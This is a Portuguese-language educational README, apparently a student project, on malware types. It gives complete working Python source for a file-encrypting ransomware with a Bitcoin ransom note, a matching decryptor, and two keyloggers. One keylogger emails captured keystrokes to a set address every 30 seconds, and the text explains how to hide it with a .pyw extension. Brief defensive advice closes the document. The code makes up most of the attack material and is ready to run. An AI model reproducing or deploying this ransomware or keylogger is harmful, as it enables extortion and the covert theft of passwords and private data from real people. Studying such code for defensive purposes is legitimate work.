# O que é Malware? ⚠️

"Malware" é um termo abreviado para "software malicioso" (do inglês malicious software).

Refere-se a qualquer tipo de software ou código de computador projetado especificamente para infiltrar-se, danificar, interromper ou obter acesso não autorizado a um sistema de computador, rede ou dispositivo, sem o consentimento do proprietário.

O objetivo principal do malware é prejudicar sistemas de computadores, podendo variar desde roubar informações sensíveis até extorquir dinheiro ou simplesmente causar perturbações.

# Tipos de Malware ☣️

🦠 **Vírus:** Arquivo *infectado* que ao ser executado pelo usuário se espalha e infecta outros arquivos.

🐛 **Worm:** O *"verme"* rasteja automaticamente pela rede, sem intervenção humana, explorando vulnerabilidades.

🐴 **Trojan:** * O famoso *"presente de grego"*. É um software malicioso disfarçado de software útil para enganar o usuário e criar uma "porta dos fundos" (backdoor) para invasores.

🔒 **Ransomware:** *Criptografa* os arquivos do usuário e *exige um pagamento* (resgate) para liberá-los.

🕵️ **Spyware:** Espiona secretamente as atividades do usuário para roubar informações (como senhas e dados bancários).

📢 **Adware:** Exibe *anúncios indesejados* (pop-ups, banners), podendo sequestrar o navegador.

👻 **Rootkit:** Esconde-se profundamente no sistema para dar controle total (nível de administrador) ao invasor, sendo muito difícil de detectar.


# Criando um Ransomware com Python
Este projeto é um exercício educacional focado em compreender como a criptografia de arquivos funciona no contexto de um ransomware simulado. O objetivo é analisar os componentes de software para fortalecer o conhecimento em cibersegurança defensiva, entendendo as táticas dos invasores para criar proteções mais eficazes.

> ⚠️ Aviso Importante:
Este conteúdo foi criado exclusivamente para fins educacionais e de pesquisa.
Nunca execute ou utilize este script para prejudicar indivíduos, empresas ou sistemas.
O uso indevido pode violar leis e resultar em sanções legais

![image](images/Captura%20de%20tela%202025-10-21%20171658.png)


#### Estrutura do Projeto:

* **Pasta MALWARE/:** diretório raiz do projeto.
* **Pasta test_files/:** nosso ambiente de teste seguro.
* **dados_confidenciais.txt:** um arquivo de exemplo para simular dados de usuário.
* **senhas.txt:** Outro arquivo de exemplo para simular dados sensíveis.
* **ransomware.py:** É o script principal que simula a ação de "ataque".
* **secret.key:** arquivo que armazena a chave de criptografia.
* **decrypt.py:** script que realizaria o processo descriptografia dos arquivos.
* **ransom_message.txt:** arquivo de texto simples que simula a "nota de resgate".

#### Criptografar um arquivo:

```bash=
from cryptography.fernet import Fernet
import os

# Function to generate a key and save it to a file
def generate_key():
    key = Fernet.generate_key()
    with open("secret.key", "wb") as key_file:
        key_file.write(key)

# Function to load the key from the current directory named `secret.key`
def load_key():
    return open("secret.key", "rb").read()

# Function to encrypt a file
def encrypt_file(file_path, key):
    fernet = Fernet(key)
    with open(file_path, "rb") as file:
        # read all file data
        file_data = file.read()
    # encrypt data
    encrypted_data = fernet.encrypt(file_data)
    with open(file_path, "wb") as file:
        # write the encrypted data back to the file
        file.write(encrypted_data)

# Function to file for encryption
def encrypt_files_in_directory(directory):
    list = []
    for root, dirs, files in os.walk(directory):
        for name in files:
            file_path = os.path.join(root, name)
            if name != "ransomware.py" and not name.endswith(".key"):
                list.append(file_path)
    return list

# Menssage to display after encryption
def display_ransom_message():
    with open("ransom_message.txt", "w") as message_file:
        message_file.write("Your files have been encrypted. To recover them, send 1 Bitcoin to the following address: 1A2b3C4d5Ef6G7h8I9j0K1L2M3N4O5P6Q7R8S9T0U")
        message_file.write("\nContact us at: 123-456-7890 or email: ransom@example.com")

# Execution
def main():
    generate_key()
    key = load_key()
    files_to_encrypt = encrypt_files_in_directory("test_files")
    for file_path in files_to_encrypt:
        encrypt_file(file_path, key)
    display_ransom_message()
    print("Encryption complete. Ransom message created in 'ransom_message.txt'.")

if __name__ == "__main__":
    main()   
```

#### Descriptografar um arquivo:

```bash=
from cryptography.fernet import Fernet
import os

def load_key():
    return open("secret.key", "rb").read()

def decrypt_file(file_path, key): 
    fernet = Fernet(key)
    with open(file_path, "rb") as file:
        # read the encrypted data
        encrypted_data = file.read()
    # decrypt data
    decrypted_data = fernet.decrypt(encrypted_data)
    with open(file_path, "wb") as file:
        # write the decrypted data back to the file
        file.write(decrypted_data)

def decrypt_files_in_directory(directory):
    list = []
    for root, dirs, files in os.walk(directory):
        for name in files:
            file_path = os.path.join(root, name)
            if name != "descrypt.py" and not name.endswith(".key"):
                list.append(file_path)
    return list

def main():
    key = load_key()
    files_to_decrypt = decrypt_files_in_directory("test_files")
    for file_path in files_to_decrypt:
        decrypt_file(file_path, key)
    print("Decryption complete.")

if __name__ == "__main__":
    main()
```

# Keylogger

Um keylogger é um tipo de programa espião (spyware) cuja única função é monitorar e registrar secretamente cada tecla que um usuário pressiona em um teclado. Ele opera de forma totalmente oculta, sem o conhecimento ou consentimento da vítima, com o objetivo principal de roubar informações confidenciais.



1. Instalar a biblioteca pynput:

```bash=
pip install pynput
pip install secure-smtplib
```

**Nosso primeiro keylogger:**
```bash=
from pynput import keyboard

IGNORE_KEYS = {keyboard.Key.shift, keyboard.Key.shift_r,
               keyboard.Key.ctrl_l, keyboard.Key.ctrl_r,
                keyboard.Key.alt_l, keyboard.Key.alt_r,
                keyboard.Key.caps_lock, keyboard.Key.pause,
                keyboard.Key.up, keyboard.Key.down,
                keyboard.Key.left, keyboard.Key.right,
                keyboard.Key.cmd, keyboard.Key.cmd_r,
                keyboard.Key.menu, keyboard.Key.home,
                keyboard.Key.end, keyboard.Key.page_up,
                keyboard.Key.page_down, keyboard.Key.insert,
                keyboard.Key.print_screen, keyboard.Key.scroll_lock,
                keyboard.Key.delete,
}

def on_press(key):
    try:
        if key not in IGNORE_KEYS:
            with open("keylog.txt", "a", encoding="utf-8") as log_file:
                log_file.write(f"{key.char}")
    except AttributeError:
        with open("keylog.txt", "a", encoding="utf-8") as log_file:
            if key == keyboard.Key.space:
                log_file.write(" ")
            elif key == keyboard.Key.enter:
                log_file.write("\n")
            elif key == keyboard.Key.tab:
                log_file.write("\t")
            elif key == keyboard.Key.backspace:
                log_file.write("[BACKSPACE]")
            elif key == keyboard.Key.esc:
                log_file.write("[ESC]")
            elif key in IGNORE_KEYS:
                pass
            else:
                log_file.write(f"[{key}]\n")
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()

```

**Tornando o keylogger invisível:**

Altere a extensão do arquivo de .py para .pyw. Isso fará com que o script seja executado de forma oculta, sem abrir ou manter o terminal visível durante a execução.

**Enviando os dados capturados:**
É possível configurar o código para enviar os dados capturados para um endereço de e-mail específico — basta informar o e-mail desejado nas configurações do programa.

![image](images/Captura%20de%20tela%202025-10-21%20223538.png)


```bash=
from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

# Email configuration
EMAIL_ADDRESS = "email@test.com" #edit
EMAIL_PASSWORD = "qwer abcd poiu zxcv" #edit
RECIPIENT_ADDRESS = "emailrecipient@test.com" #edit

def send_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = 'Keylogger Report'
        msg['From'] = EMAIL_ADDRESS
        msg['To'] = RECIPIENT_ADDRESS

        try:
            with smtplib.SMTP_SSL('smtp.gmail.com', 465) as server:
                server.login(EMAIL_ADDRESS, EMAIL_PASSWORD)
                server.sendmail(EMAIL_ADDRESS, RECIPIENT_ADDRESS, msg.as_string())
            log = ""  # Clear log after sending
        except Exception as e:
            print(f"Failed to send email: {e}")

    # Schedule the next email
    Timer(30, send_email).start()  # Send email every 30 seconds

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        
        key_name = str(key).replace("Key.", "")
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.tab:
            log += "\t"
        else:
          
            log += f"[{key_name}]"

# Initialize log and start email timer
with keyboard.Listener(on_press=on_press) as listener:
    send_email()  # Start the email sending loop
    listener.join()
```


# 🧠 Reflexão sobre Defesa: Prevenção e Contramedidas contra Malware

O estudo sobre **malware** não deve se limitar à sua estrutura e funcionamento, mas também deve estimular uma **reflexão crítica sobre defesa e prevenção**. A compreensão de como as ameaças operam permite adotar estratégias eficazes de mitigação e fortalecer os sistemas contra ataques reais.

**As principais medidas de defesa incluem:**

---

## 🔒 1. Antivírus e Antimalware

A utilização de **soluções antivírus** atualizadas é essencial. Esses sistemas analisam arquivos e comportamentos em tempo real, detectando assinaturas conhecidas de malware e padrões suspeitos.  
O uso combinado de **heurística** e **machine learning** em antivírus modernos aumenta significativamente a detecção de ameaças inéditas.

---

## 🧱 2. Firewalls

O **firewall** atua como uma barreira entre a rede interna e fontes externas, controlando o tráfego de entrada e saída com base em regras predefinidas.  
Ele ajuda a bloquear conexões não autorizadas, impede a comunicação de malwares com servidores de comando e controle (C2) e reduz a superfície de ataque da rede.

---

## 🧪 3. Sandboxing

O **sandboxing** permite executar arquivos suspeitos em um ambiente isolado e controlado, sem risco para o sistema principal.  
Essa técnica é amplamente utilizada por analistas de segurança e soluções corporativas para **observar o comportamento de programas potencialmente maliciosos** sem comprometer o ambiente real.

---

## 👥 4. Conscientização do Usuário

A **educação do usuário** é um dos pilares mais importantes da defesa.  
A maioria dos ataques bem-sucedidos explora **falhas humanas**, como cliques em links fraudulentos, downloads de anexos suspeitos ou o uso de senhas fracas.  

Treinamentos regulares sobre **engenharia social, phishing e boas práticas digitais** reduzem significativamente as chances de infecção.

---

## 💡 Conclusão

A defesa eficaz contra malware é **multicamadas** — nenhuma solução isolada é suficiente.  
Combinar ferramentas técnicas (antivírus, firewall, sandbox) com **conscientização humana e políticas de segurança bem estruturadas** cria um ambiente muito mais resiliente.  

Documentar essas medidas é essencial não apenas para **prevenção**, mas também para **resposta rápida e aprendizado contínuo** em casos de incidentes.
